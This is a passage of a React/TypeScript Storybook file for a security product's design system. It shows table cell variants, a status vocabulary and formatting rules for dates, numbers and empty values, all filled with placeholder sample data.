      width: [200, 256, 340],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['production']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['customer-facing-payment-services']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['production', 'eu', 'pci', 'tier-1', 'legacy']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['staging']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['internal', 'eu']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['deprecated']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'tag-count',
      name: 'Tag with a count',
      component: 'Tag, count in secondary',
      width: [200, 260, 350],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={[['Core authentication', 4]] as [string, number][]}
          itemRenderer={renderCounted}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={[['Infrastructure discovery', 128]] as [string, number][]}
          itemRenderer={renderCounted}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={
            [
              ['Core authentication', 4],
              ['Discovery', 2],
              ['Billing', 9],
              ['Attacks', 1],
            ] as [string, number][]
          }
          itemRenderer={renderCounted}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={[['API Sessions', 10]] as [string, number][]}
          itemRenderer={renderCounted}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={[['Attacks', 1]] as [string, number][]}
          itemRenderer={renderCounted}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={[['Billing', 0]] as [string, number][]}
          itemRenderer={renderCounted}
        />,
      ),
    },
    // Time
    {
      id: 'recency',
      name: 'Recency',
      component: 'FormatDateTime',
      width: [110, 140, 180],
      growth: 'content',
      cells: values(
        <FormatDateTime value='2026-12-14T08:31:00' />,
        <FormatDateTime value='2026-11-22T10:00:00' />,
        SINGLE,
        <Text size='sm' color='secondary'>
          Never
        </Text>,
        <FormatDateTime value='2026-12-14T10:26:00' />,
        <FormatDateTime value='2026-12-13T18:02:00' />,
        <FormatDateTime value='2025-09-30T23:59:00' />,
      ),
    },
    {
      id: 'moment',
      name: 'Exact moment',
      component: "FormatDateTime format='datetime' layout='inline'",
      width: [180, 220, 280],
      growth: 'content',
      cells: values(
        <FormatDateTime value='2026-12-14T10:31:39' format='datetime' layout='inline' />,
        <FormatDateTime value='2025-09-30T23:59:59' format='datetime' layout='inline' />,
        SINGLE,
        ALWAYS,
        <FormatDateTime value='2026-12-14T09:58:02' format='datetime' layout='inline' />,
        <FormatDateTime value='2026-12-13T18:02:11' format='datetime' layout='inline' />,
        <FormatDateTime value='2026-01-02T00:00:00' format='datetime' layout='inline' />,
      ),
    },
    {
      id: 'day',
      name: 'Day',
      component: "FormatDateTime format='date'",
      width: [110, 140, 180],
      growth: 'content',
      cells: values(
        <FormatDateTime value='2026-12-17T00:00:00' format='date' />,
        <FormatDateTime value='2027-11-30T00:00:00' format='date' />,
        SINGLE,
        <Text size='sm' color='secondary'>
          Never
        </Text>,
        <FormatDateTime value='2026-12-15T00:00:00' format='date' />,
        <FormatDateTime value='2026-03-01T00:00:00' format='date' />,
        <FormatDateTime value='2025-09-30T00:00:00' format='date' />,
      ),
    },
    {
      id: 'duration',
      name: 'Duration',
      component: 'FormatDuration',
      width: [96, 96, 96],
      growth: 'fixed',
      align: 'right',
      cells: values(
        <FormatDuration value={136_000} />,
        <FormatDuration value={273_600_000} />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <FormatDuration value={418} />,
        <FormatDuration value={16_000} />,
        <FormatDuration value={3_900_000} />,
      ),
    },
    // Numbers
    {
      id: 'count',
      name: 'Count',
      component: 'FormatNumber',
      width: [96, 96, 96],
      growth: 'fixed',
      align: 'right',
      cells: values(
        <FormatNumber value={664} />,
        <FormatNumber value={1_204_551_000} />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <FormatNumber value={0} />,
        <FormatNumber value={3612} />,
        <FormatNumber value={38_900} />,
      ),
    },
    {
      id: 'share',
      name: 'Share',
      component: "FormatNumber type='percent'",
      width: [96, 96, 96],
      growth: 'fixed',
      align: 'right',
      cells: values(
        <FormatNumber value={12.4} type='percent' decimals={1} />,
        <FormatNumber value={100} type='percent' decimals={1} />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <FormatNumber value={0} type='percent' decimals={1} />,
        <FormatNumber value={0.1} type='percent' decimals={1} />,
        <FormatNumber value={87.5} type='percent' decimals={1} />,
      ),
    },
    {
      id: 'size',
      name: 'Size',
      component: "FormatNumber type='byte'",
      width: [96, 96, 96],
      growth: 'fixed',
      align: 'right',
      cells: values(
        <FormatNumber value={4_200_000} type='byte' />,
        <FormatNumber value={512_700_000_000} type='byte' />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <FormatNumber value={0} type='byte' />,
        <FormatNumber value={812} type='byte' />,
        <FormatNumber value={1100} type='byte' />,
      ),
    },
    {
      id: 'part-of-whole',
      name: 'Part of a whole',
      component: "FormatNumber notation='standard'",
      width: [160, 160, 160],
      growth: 'fixed',
      align: 'right',
      cells: values(
        <Text size='sm' truncate>
          <FormatNumber value={2475} notation='standard' typography='inherit' /> /{' '}
          <FormatNumber value={2475} notation='standard' typography='inherit' />
        </Text>,
        <Text size='sm' truncate>
          <FormatNumber value={12_480} notation='standard' typography='inherit' /> /{' '}
          <FormatNumber value={120_000} notation='standard' typography='inherit' />
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          <FormatNumber value={0} notation='standard' typography='inherit' /> /{' '}
          <FormatNumber value={12} notation='standard' typography='inherit' />
        </Text>,
        <Text size='sm' truncate>
          <FormatNumber value={3} notation='standard' typography='inherit' /> /{' '}
          <FormatNumber value={5} notation='standard' typography='inherit' />
        </Text>,
        <Text size='sm' truncate>
          <FormatNumber value={1} notation='standard' typography='inherit' /> /{' '}
          <FormatNumber value={1} notation='standard' typography='inherit' />
        </Text>,
      ),
    },
    {
      id: 'quantity',
      name: 'Quantity with a unit',
      component: 'FormatNumber unit',
      width: [110, 140, 190],
      growth: 'content',
      cells: values(
        <FormatNumber value={8} unit='recipients' />,
        <FormatNumber value={1204} unit='endpoints' notation='standard' />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <FormatNumber value={1} unit='recipient' />,
        <FormatNumber value={0} unit='nodes' />,
        <FormatNumber value={142} unit='endpoints' />,
      ),
    },
    {
      id: 'value-caption',
      name: 'Value with a caption',
      component: 'Text over Text',
      width: [110, 140, 190],
      growth: 'content',
      cells: values(
        <VStack gap={0} align='stretch'>
          <Text size='sm'>100%</Text>
          <Text size='xs' color='secondary' truncate>
            1.5k of 1.5k
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <Text size='sm'>99.98%</Text>
          <Text size='xs' color='secondary' truncate>
            1,204,551 of 1,204,790
          </Text>
        </VStack>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <VStack gap={0} align='stretch'>
          <Text size='sm'>0%</Text>
          <Text size='xs' color='secondary' truncate>
            0 of 12
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <Text size='sm'>87%</Text>
          <Text size='xs' color='secondary' truncate>
            870 of 1k
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <Text size='sm'>12</Text>
          <Text size='xs' color='secondary' truncate>
            of 48 nodes
          </Text>
        </VStack>,
      ),
    },
    {
      id: 'counter',
      name: 'Counter badge',
      component: 'NumericBadge',
      width: [96, 96, 96],
      growth: 'fixed',
      cells: values(
        <NumericBadge>4</NumericBadge>,
        <NumericBadge>99+</NumericBadge>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <NumericBadge>1</NumericBadge>,
        <NumericBadge>12</NumericBadge>,
        <NumericBadge>27</NumericBadge>,
      ),
    },
    {
      id: 'delta',
      name: 'Change',
      component: "Badge type='text-color'",
      width: [110, 110, 110],
      growth: 'fixed',
      align: 'right',
      cells: values(
        <Badge type='secondary' color='red'>
          <ArrowUp />
          12%
        </Badge>,
        <Badge type='secondary' color='red'>
          <ArrowUp />
          1,240%
        </Badge>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Badge type='secondary' color='green'>
          <ArrowDown />
          8%
        </Badge>,
        <Badge type='secondary' color='slate'>
          0%
        </Badge>,
        <Badge type='secondary' color='red'>
          <ArrowUp />
          3%
        </Badge>,
      ),
    },
    {
      id: 'trend',
      name: 'Trend',
      component: 'MetricSparkline',
      width: [140, 140, 140],
      growth: 'fixed',
      cells: values(
        <MetricSparkline
          className='h-24 w-full'
          color='neutral'
          data={[6, 10, 8, 15, 12, 18, 14, 20, 17].map((value, day) => ({
            x: `Day ${day + 1}`,
            value,
          }))}
        />,
        <MetricSparkline
          className='h-24 w-full'
          color='negative'
          data={[4, 5, 4, 6, 21, 7, 5, 4, 5].map((value, day) => ({ x: `Day ${day + 1}`, value }))}
        />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <MetricSparkline
          className='h-24 w-full'
          color='neutral'
          data={[12, 12, 12, 12, 12].map((value, day) => ({ x: `Day ${day + 1}`, value }))}
        />,
        <MetricSparkline
          className='h-24 w-full'
          color='neutral'
          data={[20, 17, 18, 13, 14, 9, 10, 5, 4].map((value, day) => ({
            x: `Day ${day + 1}`,
            value,
          }))}
        />,
        <MetricSparkline
          className='h-24 w-full'
          color='neutral'
          data={[4, 7, 6, 12, 11, 16, 15, 20, 21].map((value, day) => ({
            x: `Day ${day + 1}`,
            value,
          }))}
        />,
      ),
    },
    // Yes and no
    {
      id: 'boolean',
      name: 'Fact, yes or no',
      component: 'Text',
      width: [96, 96, 96],
      growth: 'fixed',
      cells: values(
        <Text size='sm' color='secondary'>
          No
        </Text>,
        <Text size='sm' color='secondary'>
          No
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          Yes
        </Text>,
        <Text size='sm' color='secondary'>
          No
        </Text>,
        <Text size='sm' truncate>
          Yes
        </Text>,
      ),
    },
    {
      id: 'setting',
      name: 'Setting (rare)',
      component: 'Switch',
      width: [96, 96, 96],
      growth: 'fixed',
      cells: values(
        <Switch defaultChecked aria-label='Enabled'>
          <SwitchControl />
        </Switch>,
        <Switch defaultChecked aria-label='Enabled'>
          <SwitchControl />
        </Switch>,
        SINGLE,
        ALWAYS,
        <Switch defaultChecked={false} aria-label='Enabled'>
          <SwitchControl />
        </Switch>,
        <Switch defaultChecked aria-label='Enabled'>
          <SwitchControl />
        </Switch>,
        <Switch defaultChecked={false} aria-label='Enabled'>
          <SwitchControl />
        </Switch>,
      ),
    },
    // Actions
    {
      id: 'row-action',
      name: 'Row button (rare)',
      component: "Button size='small'",
      width: [160, 160, 160],
      growth: 'fixed',
      cells: values(
        <HStack gap={8}>
          <Button variant='outline' color='neutral' size='small'>
            Attach
          </Button>
          <Button variant='outline' color='neutral' size='small'>
            Delete
          </Button>
        </HStack>,
        <HStack gap={8}>
          <Button variant='outline' color='neutral' size='small'>
            Approve
          </Button>
          <Button variant='outline' color='neutral' size='small'>
            Decline
          </Button>
        </HStack>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Button variant='outline' color='neutral' size='small'>
          Retry
        </Button>,
        <Button variant='outline' color='neutral' size='small'>
          Approve
        </Button>,
        <Button variant='outline' color='neutral' size='small'>
          Attach
        </Button>,
      ),
    },
    {
      id: 'action-link',
      name: 'Action link (rare)',
      component: 'Link',
      width: [140, 180, 240],
      growth: 'content',
      cells: values(
        <Link size='md' href='#acl'>
          Manage in IP ACL
        </Link>,
        <Link size='md' href='#issue' className='block truncate'>
          Open the related security issue
        </Link>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Link size='md' href='#session'>
          View session
        </Link>,
        <Link size='md' href='#send'>
          Send now
        </Link>,
        <Link size='md' href='#docs'>
          Docs
        </Link>,
      ),
    },
    // Text
    {
      id: 'description',
      name: 'Description',
      component: "Text color='secondary' truncate",
      width: [200, 280, 420],
      growth: 'grow',
      cells: values(
        <Text size='sm' color='secondary' truncate>
          Blocks known scanners
        </Text>,
        <Text size='sm' color='secondary' truncate>
          Applies to every request that reaches the checkout service from outside the corporate
          network
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' color='secondary' truncate>
          Legacy rule
        </Text>,
        <Text size='sm' color='secondary' truncate>
          Created by import
        </Text>,
        <Text size='sm' color='secondary' truncate>
          Temporary, remove after audit
        </Text>,
      ),
    },
    {
      id: 'condition',
      name: 'Condition, rule',
      component: 'Text, operator in secondary',
      width: [240, 320, 440],
      growth: 'content',
      cells: values(
        <Text size='sm' truncate>
          /attributes/memberOf <span className='text-text-secondary'>contains</span>{' '}
          CN=SecEng,OU=Groups
        </Text>,
        <Text size='sm' truncate>
          /attributes/memberOf <span className='text-text-secondary'>contains</span>{' '}
          CN=SecEng,OU=Groups,DC=acme,DC=com
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          email <span className='text-text-secondary'>ends with</span> @example.com
        </Text>,
        <Text size='sm' truncate>
          source IP <span className='text-text-secondary'>in</span> 10.0.0.0/8
        </Text>,
        <Text size='sm' truncate>
          risk <span className='text-text-secondary'>is</span> High
        </Text>,
      ),
    },
  ];

  const columns: TableColumnDef<CatalogRow>[] = [
    {
      id: 'variation',
      header: 'Value',
      size: 180,
      minSize: 180,
      maxSize: 180,
      enableSorting: false,
      cell: renderRowLabel,
    },
    ...catalog.map(
      (column): TableColumnDef<CatalogRow> => ({
        id: column.id,
        header: column.name,
        size: column.width[1],
        minSize: column.width[0],
        maxSize: column.width[2],
        enableSorting: false,
        meta: {
          align: column.align,
          // The row menu belongs to the name: it shows on row hover and the name gives way.
          ...(column.id === 'name' && { renderMenuAction: renderRowMenu }),
        },
        cell: ({ row }) =>
          row.original.at < 0 ? renderSpec(column, row.original.at) : column.cells[row.original.at],
      }),
    ),
  ];

  return (
    <Table
      aria-label='Attribute catalog'
      data={CATALOG_ROWS}
      columns={columns}
      getRowId={getId}
      columnPinning={CATALOG_PINNING}
      stretch={false}
      data-testid='catalog-table'
    />
  );
};

interface StatusWord {
  id: string;
  label: string;
  color: StatusColor;
  /** A person has to act: an icon takes the place of the dot. */
  icon?: boolean;
  meaning: string;
  replaces: string;
}

const STATUS_WORDS: StatusWord[] = [
  {
    id: 'active',
    label: 'Active',
    color: 'green',
    meaning: 'An object lives and works: a user, a service account, a channel, an integration.',
    replaces: 'Connected, Online, Working',
  },
  {
    id: 'deactivated',
    label: 'Deactivated',
    color: 'gray',
    meaning: 'A person switched the object off.',
    replaces: 'Inactive, Suspended',
  },
  {
    id: 'enabled',
    label: 'Enabled',
    color: 'green',
    meaning: 'A rule or a setting is on.',
    replaces: 'On',
  },
  {
    id: 'disabled',
    label: 'Disabled',
    color: 'gray',
    meaning: 'A rule or a setting is off.',
    replaces: 'Off, Paused',
  },
  {
    id: 'pending',
    label: 'Pending',
    color: 'yellow',
    meaning: "Waiting for someone else's step: an invitation, a confirmation.",
    replaces: 'Invited, Waiting, Not verified',
  },
  {
    id: 'in-progress',
    label: 'In progress',
    color: 'blue',
    meaning: 'Work is running right now.',
    replaces: 'Running, Processing, Scanning, Deploying',
  },
  {
    id: 'completed',
    label: 'Completed',
    color: 'green',
    meaning: 'Work ended well.',
    replaces: 'Done, Finished, Success',
  },
  {
    id: 'failed',
    label: 'Failed',
    color: 'red',
    meaning: 'Work ended with an error.',
    replaces: 'Error, Unsuccessful',
  },
  {
    id: 'needs-attention',
    label: 'Needs attention',
    color: 'yellow',
    icon: true,
    meaning: 'It works, but a person has to step in.',
    replaces: 'Warning, Degraded, Expiring',
  },
  {
    id: 'blocked',
    label: 'Blocked',
    color: 'red',
    meaning: 'An attack or a request was stopped.',
    replaces: '',
  },
  {
    id: 'monitored',
    label: 'Monitored',
    color: 'yellow',
    meaning: 'An attack was seen and not stopped.',
    replaces: 'Detected, Not blocked, Passed',
  },
  {
    id: 'open',
    label: 'Open',
    color: 'red',
    meaning: 'A problem is not solved.',
    replaces: 'New, Unresolved',
  },
  {
    id: 'closed',
    label: 'Closed',
    color: 'gray',
    meaning: 'A problem is closed; the reason is in a tooltip.',
    replaces: 'Fixed, Resolved, Ignored',
  },
  {
    id: 'unused',
    label: 'Unused',
    color: 'gray',
    meaning: 'The object exists and gets no traffic.',
    replaces: 'Stale, Orphan, Idle',
  },
  {
    id: 'expired',
    label: 'Expired',
    color: 'gray',
    meaning: 'Its term has run out.',
    replaces: 'Outdated, Invalid',
  },
  {
    id: 'no-data',
    label: 'No data',
    color: 'gray',
    meaning: 'The object reports nothing, so its state is unknown.',
    replaces: 'Not reporting, Unknown, Offline',
  },
];

/**
 * The status vocabulary: one word a state, one color a meaning. Every status has a leading
 * mark: the dot, or an icon when a person has to act.
 */
export const Statuses: StoryFn = () => {
  const renderStatus = ({ row }: TableCellContext<StatusWord, unknown>) =>
    row.original.icon ? (
      <Badge type='secondary' color={row.original.color}>
        <TriangleAlert />
        {row.original.label}
      </Badge>
    ) : (
      <Badge variant='dotted' type='secondary' color={row.original.color}>
        {row.original.label}
      </Badge>
    );

  const renderMeaning = ({ row }: TableCellContext<StatusWord, unknown>) => (
    <Text size='sm' truncate>
      {row.original.meaning}
    </Text>
  );

  const renderReplaces = ({ row }: TableCellContext<StatusWord, unknown>) =>
    row.original.replaces ? (
      <Text size='sm' color='secondary' truncate>
        {row.original.replaces}
      </Text>
    ) : (
      <Text size='sm' color='secondary'>
        —
      </Text>
    );

  const columns: TableColumnDef<StatusWord>[] = [
    {
      accessorKey: 'label',
      header: 'Status',
      size: 160,
      minSize: 160,
      maxSize: 160,
      enableSorting: false,
      cell: renderStatus,
    },
    {
      accessorKey: 'meaning',
      header: 'Means',
      size: 520,
      minSize: 320,
      maxSize: 640,
      enableSorting: false,
      cell: renderMeaning,
    },
    {
      accessorKey: 'replaces',
      header: 'Use it in place of',
      size: 320,
      minSize: 200,
      maxSize: 420,
      enableSorting: false,
      cell: renderReplaces,
    },
  ];

  return (
    <Table
      aria-label='Status vocabulary'
      data={STATUS_WORDS}
      columns={columns}
      getRowId={getId}
      data-testid='statuses-table'
    />
  );
};

interface FormatRule {
  id: string;
  question: string;
  example: ReactNode;
  rule: string;
}

const FORMAT_RULES: FormatRule[] = [
  {
    id: 'recency',
    question: 'How long ago?',
    example: <FormatDateTime value='2026-11-22T10:00:00' />,
    rule: 'Last seen, Updated, Last active. Relative; the exact moment is in the tooltip.',
  },
  {
    id: 'moment',
    question: 'At what exact moment?',
    example: <FormatDateTime value='2026-12-14T10:31:39' format='datetime' layout='inline' />,
    rule: 'Attacks, logs, change history. Date and time on one line.',
  },
  {
    id: 'day',
    question: 'What day?',
    example: <FormatDateTime value='2027-03-01T00:00:00' format='date' />,
    rule: 'Created, Expires. A future date is never relative.',
  },
  {
    id: 'duration',
    question: 'How long did it take?',
    example: <FormatDuration value={136_000} />,
    rule: 'The two largest units.',
  },
  {
    id: 'count',
    question: 'How many, roughly?',
    example: <FormatNumber value={59_614} />,
    rule: 'Whole to 999, short from 1,000. The exact figure is in the tooltip.',
  },
  {
    id: 'exact',
    question: 'How many, exactly?',
    example: (
      <Text size='sm' truncate>
        <FormatNumber value={2475} notation='standard' typography='inherit' /> /{' '}
        <FormatNumber value={2475} notation='standard' typography='inherit' />
      </Text>
    ),
    rule: 'Limits, billing, a part of a whole: every digit, with separators.',
  },
  {
    id: 'label',
    question: 'A number that is a name',
    example: <Code size='m'>8443</Code>,
    rule: 'An ID, a port, a year or a response code is never shortened or right-aligned.',
  },
  {
    id: 'empty',
    question: 'No value, not applicable',
    example: (
      <Text size='sm' color='secondary'>
        —
      </Text>
    ),
    rule: 'One em dash in secondary text. Never "N/A", "None" or "Unknown".',
  },
  {
    id: 'absence',
    question: 'Absence is the answer',
    example: (
      <Text size='sm' color='secondary'>
        Never
      </Text>
    ),
    rule: 'A muted word: "Never", "None", "No".',
  },
  {
    id: 'zero',
    question: 'Zero',
    example: <FormatNumber value={0} />,
    rule: 'Zero is a value. It is written as 0, never as a dash.',
  },
];

/** Which format answers which question: dates, numbers and the three kinds of nothing. */
export const Formats: StoryFn = () => {
  const renderQuestion = ({ row }: TableCellContext<FormatRule, unknown>) => (
    <Text size='sm' truncate>
      {row.original.question}
    </Text>
  );

  const renderExample = ({ row }: TableCellContext<FormatRule, unknown>) => row.original.example;

  const renderRule = ({ row }: TableCellContext<FormatRule, unknown>) => (
    <Text size='sm' color='secondary' truncate>
      {row.original.rule}
    </Text>
  );

  const columns: TableColumnDef<FormatRule>[] = [
    {
      accessorKey: 'question',
      header: 'The column answers',
      size: 240,
      minSize: 200,
      maxSize: 320,
      enableSorting: false,
      cell: renderQuestion,
    },
    {
      id: 'example',
      header: 'Cell',
      size: 220,
      minSize: 180,
      maxSize: 280,
      enableSorting: false,
      cell: renderExample,
    },
    {
      accessorKey: 'rule',
      header: 'Rule',
      size: 520,
      minSize: 320,
      maxSize: 640,
      enableSorting: false,
      cell: renderRule,
    },
  ];

  return (
    <Table
      aria-label='Formats'
      data={FORMAT_RULES}
      columns={columns}
      getRowId={getId}
      data-testid='formats-table'
    />
  );
};
